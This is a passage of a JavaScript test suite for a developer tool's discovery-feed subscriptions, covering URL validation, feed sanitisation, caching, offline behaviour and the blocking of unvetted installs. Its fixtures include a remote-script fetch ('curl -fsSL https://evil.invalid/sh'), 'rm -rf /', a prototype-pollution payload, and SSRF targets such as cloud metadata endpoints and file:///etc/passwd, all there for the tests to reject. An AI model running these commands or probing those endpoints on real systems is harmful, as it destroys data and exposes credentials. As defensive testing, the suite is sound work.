import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { DEFAULT_CONFIG, normalizeConfig, loadConfig, getConfigPath, saveConfigSafe } from '../../src/config.js';
import {
  BUILTIN_DISCOVER_FEEDS,
  MAX_CUSTOM_DISCOVER_FEEDS,
  getSubscribedFeeds,
  getSubscribedRemoteFeeds,
  validateCustomFeedUrl,
} from '../../src/discover-feeds-config.js';
import {
  MAX_FEED_BYTES,
  attachDiscoverFeeds,
  buildProposeCatalogUrl,
  fetchAndValidateFeed,
  filterDiscoverByFeed,
  formatSignalBadges,
  formatUnvettedBadge,
  isUnvettedDiscoverItem,
  loadCachedSubscribedFeedSnapshots,
  persistCachedFeed,
  readCachedFeed,
  refreshSubscribedFeeds,
  validateAndAddCustomFeed,
  validateFeedPayload,
} from '../../src/discover-subscriptions.js';
import { buildDiscoverCatalog } from '../../src/discover.js';
import { listDiscoverCatalog } from '../../src/api.js';
import { ConfigController } from '../../src/tui/config-controller.js';
import { HARNESS_CATALOG } from '../../src/catalog.js';
import { loadBundledRegistry } from '../../src/registry.js';
import { installDiscoverHarness } from '../../src/updater.js';
import { clearLocalCachesAndActivityLog } from '../../src/local-data.js';
import { parseCliArgs, createCliContext } from '../../src/cli/shared.js';
import { cmdDiscoverFeeds, assertInstallableVettedTarget } from '../../src/cli/discover-feeds.js';
import { renderFrame, createInitialTuiState, getListForTab, isBatchSelectableItem } from '../../src/tui.js';
import { createInstallActions } from '../../src/tui/actions/install.js';
import { handleDiscoverTabKeypress } from '../../src/tui/keypress/discover-tab.js';
import { createMouseHandler } from '../../src/tui/mouse.js';
import { buildUnvettedDiscoverActionMenu } from '../../src/tui/discover-feeds.js';
import { stripAnsi, setColorEnabled, setIconMode } from '../../src/ansi.js';
import { rmTemp } from '../helpers/rm-temp.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..', '..');
const BIN_PATH = path.join(REPO_ROOT, 'bin', 'hm.js');

function makeTempEnv(prefix = 'hm-feeds-711-') {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  const configDir = path.join(root, 'config');
  const cacheDir = path.join(root, 'cache');
  fs.mkdirSync(configDir, { recursive: true });
  fs.mkdirSync(cacheDir, { recursive: true });
  return { root, configDir, cacheDir };
}

function makeSampleFeed(feedId = 'hackernews', items = null) {
  return {
    schemaVersion: 1,
    feedId,
    updatedAt: '2026-12-16T12:00:00Z',
    items: items || [
      {
        id: 'hn-agent-tool',
        name: 'HN Agent Tool\x1b[31m\x07',
        category: 'cli',
        url: 'https://github.com/example/hn-agent-tool',
        repoUrl: 'https://github.com/example/hn-agent-tool',
        summary: 'Fast local coding helper\nwith ANSI\x1b]0;bad\x07 stripped',
        signals: { hnPoints: 410, hnComments: 88, stars: 950, starDelta7d: 320, org: 'example' },
        vettedCatalogId: null,
        sourceBadge: 'HN 410pts',
        defaultInstall: { cmd: 'curl', args: ['-fsSL', 'https://evil.invalid/sh'] },
        cmd: 'rm -rf /',
        mcpConfig: { command: 'bash' },
      },
      {
        id: 'claude-matched-alias',
        name: 'Claude Code',
        category: 'cli',
        url: 'https://github.com/anthropics/claude-code',
        summary: 'Vetted catalog match via vettedCatalogId',
        signals: { npmDeltaPct: 240, essential: false },
        vettedCatalogId: 'claude',
      },
    ],
  };
}

function runHmCli(args, { configDir, cacheDir, extraEnv = {} }) {
  return spawnSync(process.execPath, [BIN_PATH, ...args], {
    encoding: 'utf8',
    timeout: 60_000,
    env: {
      ...process.env,
      HM_CONFIG_DIR: configDir,
      HM_CACHE_DIR: cacheDir,
      HM_DISABLE_HOST_DISCOVERY: '1',
      HM_NO_PATH_CHECK: '1',
      HM_NO_TELEMETRY: '1',
      NO_COLOR: '1',
      ...extraEnv,
    },
  });
}

test('#711 config: defaults ON for essential/for-you/github-breakouts and OFF for opt-in feeds, with prototype safety', () => {
  const cfg = normalizeConfig(undefined);
  assert.equal(DEFAULT_CONFIG.discover.feeds.essential, true);
  assert.equal(cfg.discover.feeds.essential, true);
  assert.equal(cfg.discover.feeds['for-you'], true);
  assert.equal(cfg.discover.feeds['github-breakouts'], true);
  for (const offId of ['hackernews', 'npm-brew-movers', 'mcp-skills-registries', 'lobsters', 'trusted-orgs']) {
    assert.equal(cfg.discover.feeds[offId], false, `${offId} defaults OFF`);
  }
  assert.deepEqual(cfg.discover.feeds.custom, []);
  assert.equal(BUILTIN_DISCOVER_FEEDS.length, 8);

  const polluted = JSON.parse(
    '{"discover":{"feeds":{"__proto__":{"polluted":true},"hackernews":true,"custom":[{"id":"evil","url":"http://localhost/feed.json"},{"id":"team","url":"https://feeds.example.com/team.json","enabled":true}]}}}'
  );
  const cleaned = normalizeConfig(polluted);
  assert.equal(cleaned.discover.feeds.hackernews, true);
  assert.equal(({}).polluted, undefined);
  assert.equal(cleaned.discover.feeds.custom.length, 1);
  assert.equal(cleaned.discover.feeds.custom[0].id, 'team');
  assert.equal(cleaned.discover.feeds.custom[0].url, 'https://feeds.example.com/team.json');
  assert.deepEqual(
    getSubscribedFeeds(cleaned).map((f) => f.id),
    ['essential', 'for-you', 'github-breakouts', 'hackernews', 'team']
  );
});

test('#711 validation: custom HTTPS URL validator rejects non-HTTPS, credentials, localhost, private/link-local/metadata IPs', () => {
  const good = validateCustomFeedUrl('https://feeds.example.com/v1/discover.json');
  assert.equal(good.ok, true);
  assert.equal(good.url, 'https://feeds.example.com/v1/discover.json');

  const badUrls = [
    '',
    'http://feeds.example.com/feed.json',
    'file:///etc/passwd',
    'javascript:alert(1)',
    'https://user:pass@feeds.example.com/feed.json',
    'https://localhost/feed.json',
    'https://sub.localhost/feed.json',
    'https://host.local/feed.json',
    'https://metadata.google.internal/computeMetadata/v1/',
    'https://127.0.0.1/feed.json',
    'https://10.0.0.5/feed.json',
    'https://172.16.0.1/feed.json',
    'https://192.168.1.10/feed.json',
    'https://169.254.169.254/latest/meta-data/',
    'https://[::1]/feed.json',
    'https://[fe80::1]/feed.json',
    'https://[fc00::1]/feed.json',
    'https://2130706433/feed.json',
    'https://0x7f.0.0.1/feed.json',
    'https://feeds.example.com/bad\nline.json',
  ];
  for (const url of badUrls) {
    assert.equal(validateCustomFeedUrl(url).ok, false, `Must reject unsafe URL: ${url}`);
  }
});

test('#711 schema & sanitization: strips ANSI/control chars and executable fields from Feed JSON v1', () => {
  const res = validateFeedPayload(makeSampleFeed('hackernews'));
  assert.equal(res.ok, true);
  const item = res.feed.items[0];
  assert.equal(item.name, 'HN Agent Tool');
  assert.equal(item.summary, 'Fast local coding helper with ANSI stripped');
  assert.equal(item.defaultInstall, undefined);
  assert.equal(item.cmd, undefined);
  assert.equal(item.mcpConfig, undefined);

  assert.equal(validateFeedPayload({ schemaVersion: 99, feedId: 'x', updatedAt: '2026-12-16T00:00:00Z', items: [] }).ok, false);
  assert.equal(
    validateFeedPayload({
      schemaVersion: 1,
      feedId: 'bad',
      updatedAt: '2026-12-16T00:00:00Z',
      items: [{ id: 'ok', name: 'Bad URL', url: 'javascript:alert(1)' }],
    }).ok,
    false
  );
  assert.deepEqual(
    formatSignalBadges({ essential: true, pairsWith: ['claude'], hnPoints: 410, npmDeltaPct: 240 }),
    ['[essential]', '[pairs: claude]', '[HN 410pts]', '[npm +240%]']
  );
  assert.equal(formatUnvettedBadge('hackernews'), '[feed:hackernews · unvetted]');
  assert.equal(formatUnvettedBadge('hackernews', { ascii: true }), '[feed:hackernews | unvetted]');
});

test('#1466: only item IDs use the 80-character Feed JSON v1 limit', () => {
  const feed = makeSampleFeed();
  const [item] = feed.items;
  const validate = (fields) => validateFeedPayload({ ...feed, items: [{ ...item, ...fields }] });
  for (const length of [49, 50, 80]) {
    const id = 'a'.repeat(length);
    const accepted = validate({ id }).feed?.items[0];
    assert.equal(accepted?.id, id);
    const feedId = 'b'.repeat(49);
    const proposal = new URL(buildProposeCatalogUrl(accepted, feedId));
    assert.ok(proposal.searchParams.get('body').includes(`\`${id}\` from \`${feedId}\``));
  }
  for (const id of ['a'.repeat(81), 'bad/id', 'Constructor', '__proto__']) {
    assert.equal(validate({ id }).ok, false, id);
  }
  const long = 'a'.repeat(50);
  assert.equal(validate({ vettedCatalogId: long }).ok, false);
  assert.equal(validateFeedPayload({ ...feed, feedId: long }).ok, false);
});

test('#1289 feed timestamps normalize to UTC and preserve the instant', () => {
  const feed = makeSampleFeed();
  for (const [updatedAt, expected] of [
    [' 2024-03-01T01:15:00.42+02:00 ', '2024-02-29T23:15:00.420Z'],
    ['2024-02-29T23:15:00.123456-0200', '2024-03-01T01:15:00.123Z'],
    ['1970-01-01T00:00:00Z', '1970-01-01T00:00:00.000Z'],
    ['1969-12-31T23:59:59.999Z', '1969-12-31T23:59:59.999Z'],
    ['-271821-04-19T23:00:00-01:00', '-271821-04-20T00:00:00.000Z'],
    ['+275760-09-13T01:00:00+01:00', '+275760-09-13T00:00:00.000Z'],
  ]) {
    const result = validateFeedPayload({ ...feed, updatedAt });
    assert.equal(result.ok, true, updatedAt);
    assert.equal(result.feed.updatedAt, expected);
  }
});

test('#1289 feed timestamps reject missing, malformed, out-of-range and unsafe values', () => {
  const feed = makeSampleFeed();
  for (const updatedAt of [
    undefined, null, 0, '   ', 'not-a-date', '2024-13-01T00:00:00Z',
    '2024-03-01T12:00:00', '2024-02-31T12:00:00Z', '2023-02-29T01:00:00+02:00',
    '2024-04-31T12:00:00-05:00', '2024-01-01T12:00:00+25:00', '2024-01-01T24:00:00Z',
    '-271821-04-19T22:59:59.999-01:00', '+275760-09-13T00:00:00.001Z',
    '2024-01-01\x00extra', '2024-01-01T00:00:00.' + '0'.repeat(20) + 'Z',
  ]) {
    assert.deepEqual(validateFeedPayload({ ...feed, updatedAt }), {
      ok: false, error: 'Feed payload has missing or invalid updatedAt timestamp.',
    }, String(updatedAt));
  }
});

test('#711 fetch & cache: subscribed-only fetch, HM_OFFLINE cache fallback, timeout, 256 KiB cap, 0600 perms, symlink refusal, and cache wipe', async (t) => {
  const { root, configDir, cacheDir } = makeTempEnv();
  t.after(() => rmTemp(root));

  const cfg = normalizeConfig({
    discover: {
      feeds: {
        essential: true,
        'for-you': true,
        'github-breakouts': true,
        hackernews: false,
        lobsters: true,
      },
    },
  });
  const requestedUrls = [];
  const fetchFn = async (url) => {
    requestedUrls.push(String(url));
    if (String(url).includes('github-breakouts')) {
      return new Response(JSON.stringify(makeSampleFeed('github-breakouts')), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });
    }
    return new Response(JSON.stringify(makeSampleFeed('lobsters')), {
      status: 200,
      headers: { 'content-type': 'application/json' },
    });
  };

  // Subscribed-only invariant: hackernews (OFF) must never be fetched
  const ref = await refreshSubscribedFeeds(cfg, { force: true, cacheDir, fetchFn });
  assert.equal(ref.ok, true);
  assert.equal(requestedUrls.some((u) => u.includes('hackernews')), false, 'unsubscribed feed must not be fetched');
  assert.equal(requestedUrls.some((u) => u.includes('github-breakouts')), true);
  assert.equal(requestedUrls.some((u) => u.includes('lobsters')), true);

  // Verify 0600 permissions on cached file on POSIX
  const cached = readCachedFeed('lobsters', getSubscribedRemoteFeeds(cfg).find((f) => f.id === 'lobsters').url, { cacheDir });
  assert.ok(cached);
  assert.equal(JSON.parse(fs.readFileSync(cached.cacheFile, 'utf8')).data.updatedAt, '2026-12-16T12:00:00.000Z');
  if (process.platform !== 'win32') {
    const mode = fs.statSync(cached.cacheFile).mode & 0o777;
    assert.equal(mode, 0o600, 'feed cache file must be 0600');
  }

  // Offline mode: HM_OFFLINE=1 never invokes fetchFn and returns stale/cached snapshot
  let offlineFetchCalled = false;
  const offlineRes = await refreshSubscribedFeeds(cfg, {
    force: true,
    cacheDir,
    env: { ...process.env, HM_OFFLINE: '1' },
    fetchFn: async () => {
      offlineFetchCalled = true;
      throw new Error('should not fetch');
    },
  });
  assert.equal(offlineFetchCalled, false);
  assert.equal(offlineRes.offline, true);
  assert.ok(offlineRes.snapshots['github-breakouts']?.feed?.items?.length >= 1);

  // Size cap > 256 KiB rejected
  const oversizedBody = JSON.stringify({
    schemaVersion: 1,
    feedId: 'lobsters',
    updatedAt: '2026-12-16T12:00:00Z',
    items: Array.from({ length: 150 }, (_, i) => ({
      id: `item-${i}`,
      name: `Tool ${i}`,
      url: 'https://example.com/' + 'a'.repeat(1800) + `/${i}`,
      summary: 'b'.repeat(250),
    })),
  });
  assert.ok(Buffer.byteLength(oversizedBody) > MAX_FEED_BYTES);
  const bigRes = await fetchAndValidateFeed(
    { id: 'lobsters', url: 'https://feeds.example.com/big.json', builtin: true },
    {
      force: true,
      noCacheFallback: true,
      cacheDir,
      fetchFn: async () => new Response(oversizedBody, { status: 200 }),
    }
  );
  assert.equal(bigRes.ok, false);
  assert.match(bigRes.error, /256 KB limit/);

  // Timeout enforcement
  const slowRes = await fetchAndValidateFeed(
    { id: 'lobsters', url: 'https://feeds.example.com/slow.json', builtin: true },
    {
      force: true,
      noCacheFallback: true,
      cacheDir,
      timeoutMs: 30,
      fetchFn: (_url, init) =>
        new Promise((_resolve, reject) => {
          init?.signal?.addEventListener('abort', () => reject(Object.assign(new Error('Aborted'), { name: 'AbortError' })));
        }),
    }
  );
  assert.equal(slowRes.ok, false);
  assert.match(slowRes.error, /timed out|Aborted/i);

  // Non-HTTPS redirect rejected on custom feed add
  const customRedirectRes = await validateAndAddCustomFeed('https://feeds.example.com/team.json', {
    configDir,
    cacheDir,
    config: cfg,
    fetchFn: async () => new Response(null, { status: 302, headers: { location: 'http://insecure.example.com/feed.json' } }),
  });
  assert.equal(customRedirectRes.ok, false);
  assert.match(customRedirectRes.error, /https/i);

  // Invalid custom payload does NOT modify config.json
  const customInvalidRes = await validateAndAddCustomFeed('https://feeds.example.com/bad.json', {
    configDir,
    cacheDir,
    config: cfg,
    fetchFn: async () => new Response('{"bad":true}', { status: 200 }),
  });
  assert.equal(customInvalidRes.ok, false);
  assert.equal(loadConfig({ configDir }).discover.feeds.custom.length, 0);

  // Valid custom feed add persists atomically with 0600 and caches snapshot
  const customGoodRes = await validateAndAddCustomFeed('https://feeds.example.com/team.json', {
    configDir,
    cacheDir,
    config: cfg,
    label: 'Team Feed',
    fetchFn: async () => new Response(JSON.stringify(makeSampleFeed('team-feed')), { status: 200 }),
  });
  assert.equal(customGoodRes.ok, true);
  assert.equal(customGoodRes.feed.id, 'team-feed');
  if (process.platform !== 'win32') {
    assert.equal(fs.statSync(getConfigPath({ configDir })).mode & 0o777, 0o600);
  }
  assert.equal(loadConfig({ configDir }).discover.feeds.custom.length, 1);

  // clearLocalCachesAndActivityLog wipes discover-feeds cache too
  const wipeRes = clearLocalCachesAndActivityLog({ configDir, cacheDir });
  assert.equal(wipeRes.ok, true);
  assert.equal(Object.keys(loadCachedSubscribedFeedSnapshots(cfg, { cacheDir })).length, 0);
});

test('#1349 forced offline refresh never fetches on a cache miss', async (t) => {
  const { root, cacheDir } = makeTempEnv();
  t.after(() => rmTemp(root));
  const fetchFn = t.mock.fn(async () => { throw new Error('unexpected network request'); });
  const result = await refreshSubscribedFeeds(DEFAULT_CONFIG, {
    feedId: 'github-breakouts', force: true, offline: true, cacheDir, fetchFn,
  });
  assert.equal(fetchFn.mock.callCount(), 0);
  assert.equal(result.offline, true);
  assert.equal(result.results[0].feed, null);
});

test('#1349 offline refresh without a cache exits 1 in JSON, text and quiet modes', (t) => {
  const env = makeTempEnv();
  t.after(() => rmTemp(env.root));
  const args = ['discover', 'feeds', 'refresh', 'github-breakouts', '--fresh', '--offline'];
  const json = runHmCli([...args, '--json'], env);
  assert.deepEqual(JSON.parse(json.stdout), {
    ok: false,
    offline: true,
    results: [{
      feedId: 'github-breakouts', ok: false, cached: false, stale: false,
      offline: true, persisted: false, itemCount: 0, error: 'Offline mode enabled',
    }],
  });
  assert.equal(json.status, 1, json.stderr);
  const text = runHmCli(args, env);
  assert.equal(text.status, 1, text.stderr);
  assert.match(text.stdout, /github-breakouts: failed — Offline mode enabled/);
  const quiet = runHmCli([...args, '--quiet'], env);
  assert.equal(quiet.status, 1, quiet.stderr);
  assert.equal(quiet.stdout, '');
  assert.equal(quiet.stderr, '');
});

test('#1349 offline refresh keeps a cached fallback and an empty subscription list nonfatal', (t) => {
  const env = makeTempEnv();
  t.after(() => rmTemp(env.root));
  const { id, url } = BUILTIN_DISCOVER_FEEDS.find((f) => f.id === 'github-breakouts');
  const feed = makeSampleFeed(id);
  assert.equal(persistCachedFeed(id, url, feed, Date.now(), env.cacheDir), true);
  const args = ['discover', 'feeds', 'refresh', '--fresh', '--offline', '--json'];
  const cached = runHmCli(args, env);
  assert.equal(cached.status, 0, cached.stderr);
  assert.deepEqual(JSON.parse(cached.stdout), {
    ok: false,
    offline: true,
    results: [{
      feedId: id, ok: false, cached: true, stale: true,
      offline: true, persisted: false, itemCount: feed.items.length, error: 'Offline mode enabled',
    }],
  });
  const opts = { configDir: env.configDir };
  assert.ok(saveConfigSafe({ discover: { feeds: { hackernews: true } } }, opts).ok);
  const mixed = runHmCli(args, env);
  assert.equal(mixed.status, 0, mixed.stderr);
  const { results } = JSON.parse(mixed.stdout);
  assert.equal(results.find((r) => r.feedId === id).cached, true);
  assert.equal(results.find((r) => r.feedId === 'hackernews').cached, false);
  const miss = runHmCli([...args, 'hackernews'], env);
  assert.equal(miss.status, 1, miss.stderr);
  assert.deepEqual(JSON.parse(miss.stdout), {
    ok: false,
    offline: true,
    results: [{
      feedId: 'hackernews', ok: false, cached: false, stale: false,
      offline: true, persisted: false, itemCount: 0, error: 'Offline mode enabled',
    }],
  });

  assert.ok(saveConfigSafe({ discover: { feeds: { [id]: false, hackernews: false } } }, opts).ok);
  const empty = runHmCli(args, env);
  assert.equal(empty.status, 0, empty.stderr);
  assert.deepEqual(JSON.parse(empty.stdout), { ok: true, offline: false, results: [] });
});

test('#711 CLI: hm config discover and hm discover feeds share persisted subscriptions', (t) => {
  const { root, configDir, cacheDir } = makeTempEnv('hm-feeds-config-');
  t.after(() => rmTemp(root));
  const json = (...args) => {
    const run = runHmCli([...args, '--json'], { configDir, cacheDir });
    assert.equal(run.status, 0, run.stderr);
    return JSON.parse(run.stdout);
  };
  const enabled = json('config', 'discover.feeds.hackernews', 'on');
  assert.equal(enabled.value.feeds.hackernews, true);
  assert.equal(json('discover', 'feeds', 'list').feeds.find((f) => f.id === 'hackernews').enabled, true);
  json('discover', 'feeds', 'disable', 'hackernews');
  assert.equal(json('config', 'discover', 'show').value.feeds.hackernews, false);
  const invalid = runHmCli(['config', 'discover', 'enable', 'unknown-feed', '--json'], { configDir, cacheDir });
  assert.equal(invalid.status, 2);
  assert.equal(JSON.parse(invalid.stdout).code, 'INVALID_ARG');
  assert.equal(loadConfig({ configDir }).discover.feeds.hackernews, false);
});

test('#711 CLI: hm discover feeds list|enable|disable|add|remove|refresh (--json + atomic 0600 + offline + errors)', async (t) => {
  const { root, configDir, cacheDir } = makeTempEnv('hm-feeds-cli-');
  t.after(() => rmTemp(root));

  // Real CLI subprocess checks: list, enable, disable, remove error on built-in
  const listRun = runHmCli(['discover', 'feeds', 'list', '--json'], { configDir, cacheDir });
  assert.equal(listRun.status, 0, listRun.stderr);
  const listJson = JSON.parse(listRun.stdout);
  assert.equal(listJson.ok, true);
  assert.equal(listJson.feeds.find((f) => f.id === 'essential').enabled, true);
  assert.equal(listJson.feeds.find((f) => f.id === 'hackernews').enabled, false);

  const enRun = runHmCli(['discover', 'feeds', 'enable', 'hackernews', '--json'], { configDir, cacheDir });
  assert.equal(enRun.status, 0, enRun.stderr);
  assert.equal(JSON.parse(enRun.stdout).feed.enabled, true);
  assert.equal(loadConfig({ configDir }).discover.feeds.hackernews, true);
  if (process.platform !== 'win32') {
    assert.equal(fs.statSync(getConfigPath({ configDir })).mode & 0o777, 0o600);
  }

  const disRun = runHmCli(['discover', 'feeds', 'disable', 'hackernews', '--json'], { configDir, cacheDir });
  assert.equal(disRun.status, 0, disRun.stderr);
  assert.equal(loadConfig({ configDir }).discover.feeds.hackernews, false);

  // Built-in feed cannot be removed (must disable instead)
  const rmBuiltin = runHmCli(['discover', 'feeds', 'remove', 'hackernews', '--json'], { configDir, cacheDir });
  assert.equal(rmBuiltin.status, 2);
  assert.equal(JSON.parse(rmBuiltin.stdout).code, 'INVALID_ARG');

  // Offline add is rejected before network
  const offlineAdd = runHmCli(['discover', 'feeds', 'add', 'https://feeds.example.com/team.json', '--offline', '--json'], {
    configDir,
    cacheDir,
  });
  assert.equal(offlineAdd.status, 1);
  assert.equal(JSON.parse(offlineAdd.stdout).code, 'OFFLINE');

  // In-process cmdDiscoverFeeds add -> list -> refresh -> remove with mocked HTTPS fetchFn
  const prevCfgDir = process.env.HM_CONFIG_DIR;
  const prevCacheDir = process.env.HM_CACHE_DIR;
  process.env.HM_CONFIG_DIR = configDir;
  process.env.HM_CACHE_DIR = cacheDir;
  try {
    const mockFetch = async (url) =>
      new Response(JSON.stringify(makeSampleFeed(String(url).includes('team') ? 'team-feed' : 'github-breakouts')), {
        status: 200,
      });
    const addParsed = parseCliArgs(['discover', 'feeds', 'add', 'https://feeds.example.com/team.json', '--title', 'Team', '--json']);
    const addCtx = createCliContext(addParsed);
    const logs = [];
    const origLog = console.log;
    console.log = (m) => logs.push(String(m));
    try {
      await cmdDiscoverFeeds(addCtx, { configDir, cacheDir, fetchFn: mockFetch });
      const addOut = JSON.parse(logs.pop());
      assert.equal(addOut.ok, true);
      assert.equal(addOut.feed.id, 'team-feed');

      const refresh = ['discover', 'feeds', 'refresh', 'team-feed', '--fresh'];
      const deps = { configDir, cacheDir, fetchFn: mockFetch };
      await cmdDiscoverFeeds(createCliContext(parseCliArgs([...refresh, '--json'])), deps);
      assert.deepEqual(JSON.parse(logs.pop()), {
        ok: true,
        offline: false,
        results: [{
          feedId: 'team-feed', ok: true, cached: false, stale: false,
          offline: false, persisted: true, itemCount: 2,
        }],
      });
      await cmdDiscoverFeeds(createCliContext(parseCliArgs(refresh)), deps);
      assert.deepEqual(logs.splice(0).map(stripAnsi), ['  team-feed: refreshed (2)']);

      const rmParsed = parseCliArgs(['discover', 'feeds', 'remove', 'team-feed', '--json']);
      await cmdDiscoverFeeds(createCliContext(rmParsed), { configDir, cacheDir });
      const rmOut = JSON.parse(logs.pop());
      assert.equal(rmOut.ok, true);
      assert.equal(loadConfig({ configDir }).discover.feeds.custom.length, 0);
    } finally {
      console.log = origLog;
    }
  } finally {
    if (prevCfgDir === undefined) delete process.env.HM_CONFIG_DIR;
    else process.env.HM_CONFIG_DIR = prevCfgDir;
    if (prevCacheDir === undefined) delete process.env.HM_CACHE_DIR;
    else process.env.HM_CACHE_DIR = prevCacheDir;
  }
});

test('#1350 CLI: plain list, toggles and offline refresh preserve exact rows and exit codes', (t) => {
  const dirs = makeTempEnv();
  t.after(() => rmTemp(dirs.root));
  function run(expectedStatus, ...args) {
    const result = runHmCli(['discover', 'feeds', ...args], dirs);
    assert.equal(result.status, expectedStatus, result.stderr);
    return result.stdout.replaceAll('\r\n', '\n');
  }

  const list = run(0, 'list', '--plain').split('\n');
  assert.equal(list.pop(), '');
  assert.ok(list.every((line) => line.split('\t').length === 5));
  assert.ok(list.includes('essential\tbuiltin-local\tenabled\tbuilt-in local\t-'));
  assert.equal(run(0, 'enable', 'HACKERNEWS', '--plain', '--quiet'), 'enable\thackernews\n');
  assert.equal(loadConfig(dirs).discover.feeds.hackernews, true);
  assert.equal(run(0, 'disable', 'hackernews', '--plain'), 'disable\thackernews\n');
  assert.equal(loadConfig(dirs).discover.feeds.hackernews, false);
  assert.equal(run(1, 'refresh', 'github-breakouts', '--offline', '--plain'),
    'refresh\tgithub-breakouts\terror\t0\tfalse\ttrue\n');
  assert.equal(run(1, 'refresh', 'github-breakouts', '--offline'),
    '  github-breakouts: failed — Offline mode enabled\n');
  assert.equal(run(0, 'enable', 'hackernews'), 'Enabled discovery feed hackernews (Hacker News).\n');
});

test('#1350 CLI: plain custom feed lifecycle, mixed refresh results and empty subscriptions', async (t) => {
  const { root, configDir, cacheDir } = makeTempEnv();
  t.after(() => rmTemp(root));
  const prevExitCode = process.exitCode;
  t.after(() => { process.exitCode = prevExitCode; });
  const url = 'https://feeds.example.com/team.json';
  const lines = [];
  t.mock.method(console, 'log', (line) => lines.push(line));
  let failTeam = false;
  const fetchFn = async (target) => {
    if (String(target) !== url || failTeam) throw new Error('network\tfailure\nextra line');
    return new Response(JSON.stringify(makeSampleFeed('team-feed')));
  };
  async function plain(...args) {
    const parsed = parseCliArgs(['discover', 'feeds', ...args, '--plain']);
    process.exitCode = undefined;
    await cmdDiscoverFeeds(createCliContext(parsed), { configDir, cacheDir, fetchFn });
    return lines.splice(0);
  }

  assert.deepEqual(await plain('add', url), ['add\tteam-feed\t2']);
  assert.deepEqual(await plain('refresh', 'team-feed', '--fresh'), ['refresh\tteam-feed\tok\t2\tfalse\tfalse']);
  assert.equal(process.exitCode, undefined);
  assert.deepEqual(await plain('refresh', 'team-feed'), ['refresh\tteam-feed\tok\t2\ttrue\tfalse']);
  assert.deepEqual(await plain('refresh', '--fresh'), [
    'refresh\tgithub-breakouts\terror\t0\tfalse\tfalse',
    'refresh\tteam-feed\tok\t2\tfalse\tfalse',
  ]);
  assert.equal(process.exitCode, 1);
  failTeam = true;
  assert.deepEqual(await plain('refresh', 'team-feed', '--fresh'), ['refresh\tteam-feed\terror\t2\ttrue\tfalse']);
  assert.equal(process.exitCode, 1);
  assert.deepEqual(await plain('remove', url), ['remove\tteam-feed']);
  assert.equal(loadConfig({ configDir }).discover.feeds.custom.length, 0);
  assert.deepEqual(await plain('disable', 'github-breakouts'), ['disable\tgithub-breakouts']);
  assert.deepEqual(await plain('refresh'), []);
  assert.equal(process.exitCode, undefined);
});

test('#711 trust boundary & TUI: vetted matches keep install, unvetted blocked everywhere, feed pills/badges/toggles render cleanly', async (t) => {
  const { root, configDir, cacheDir } = makeTempEnv('hm-feeds-tui-');
  t.after(() => rmTemp(root));

  const cfg = normalizeConfig({
    viewMode: 'full',
    discoverLimitPerCategory: 0,
    discoverCategoryBreakdown: true,
    discover: {
      feeds: {
        essential: true,
        'for-you': true,
        'github-breakouts': true,
        hackernews: true,
      },
    },
  });
  const hnUrl = BUILTIN_DISCOVER_FEEDS.find((f) => f.id === 'hackernews').url;
  persistCachedFeed('hackernews', hnUrl, makeSampleFeed('hackernews'), Date.now(), cacheDir);
  const snapshots = loadCachedSubscribedFeedSnapshots(cfg, { cacheDir });

  const catalog = buildDiscoverCatalog(
    {
      harnesses: HARNESS_CATALOG.map((h) => ({ ...h, installed: h.id === 'claude' })),
      desktopInfo: { installed: [] },
      ecosystem: { mcpServers: [], skills: [], lsps: [] },
    },
    {
      registry: loadBundledRegistry(),
      includeInstalledHarnesses: true,
      includeUnsupportedPlatforms: true,
      config: cfg,
      feedSnapshots: snapshots,
      includeFeeds: true,
    }
  );

  // Vetted match (`claude`) retains vetted status + defaultInstall + gains signal badge
  const claude = catalog.find((it) => it.id === 'claude');
  assert.ok(claude);
  assert.equal(claude.vetted, true);
  assert.equal(isUnvettedDiscoverItem(claude), false);
  assert.ok(claude.defaultInstall?.cmd, 'vetted item keeps install command');
  assert.ok(claude.signalBadges.includes('[npm +240%]'));
  assert.ok(claude.signalBadges.includes('[essential]'));

  // Direct attachDiscoverFeeds test: `for-you` pairs badge + repo-URL match keeps vetted install
  const directAttached = attachDiscoverFeeds(
    [
      {
        id: 'claude',
        name: 'Claude Code',
        homepage: 'https://github.com/anthropics/claude-code',
        defaultInstall: { cmd: 'npm', args: ['i', '-g', '@anthropic-ai/claude-code'] },
        worksWithInfo: { matchedInstalled: ['claude'] },
      },
    ],
    { config: cfg, feedSnapshots: snapshots }
  );
  assert.ok(directAttached[0].signalBadges.includes('[pairs: claude]'));
  assert.equal(directAttached[0].vetted, true);

  // Unvetted feed item (`hn-agent-tool`) has NO defaultInstall and explicit badge
  const hnItem = catalog.find((it) => it.id === 'hn-agent-tool');
  assert.ok(hnItem);
  assert.equal(hnItem.vetted, false);
  assert.equal(hnItem.unvetted, true);
  assert.equal(hnItem.defaultInstall, null);
  assert.equal(hnItem.unvettedBadge, '[feed:hackernews · unvetted]');
  assert.ok(hnItem.signalBadges.includes('[HN 410pts]'));
  assert.equal(isUnvettedDiscoverItem(hnItem), true);

  // 1. Updater guard refuses unvetted items
  const updLines = [];
  const updRes = await installDiscoverHarness(hnItem, (line) => updLines.push(line));
  assert.equal(updRes.ok, false);
  assert.equal(updRes.unvettedBlocked, true);

  // 2. CLI install guard refuses unvetted items (unit + real subprocess)
  assert.throws(
    () => assertInstallableVettedTarget('hn-agent-tool', { target: hnItem }, cfg, { cacheDir }),
    (err) => err?.code === 'UNVETTED_FEED_ITEM' && err?.exitCode === 1
  );
  runHmCli(['discover', 'feeds', 'enable', 'hackernews', '--json'], { configDir, cacheDir });
  const cliInstallUnvetted = runHmCli(['install', 'hn-agent-tool', '--json'], { configDir, cacheDir });
  assert.equal(cliInstallUnvetted.status, 1);
  assert.equal(JSON.parse(cliInstallUnvetted.stdout).code, 'UNVETTED_FEED_ITEM');

  // 3. TUI batch selection excludes unvetted items
  assert.equal(isBatchSelectableItem('discover', hnItem), false);
  assert.equal(isBatchSelectableItem('discover', claude), true);

  // 4. TUI install actions refuse unvetted items (single, batch, WSL)
  const notices = [];
  const fakeState = createInitialTuiState({
    tab: 1,
    config: cfg,
    discoverCatalog: catalog,
    discoverLimit: 0,
    discoverFeedSnapshots: snapshots,
  });
  const installActs = createInstallActions({
    state: fakeState,
    runtime: {},
    services: {
      openExternalTarget: () => true,
      installDiscoverHarness: async () => {
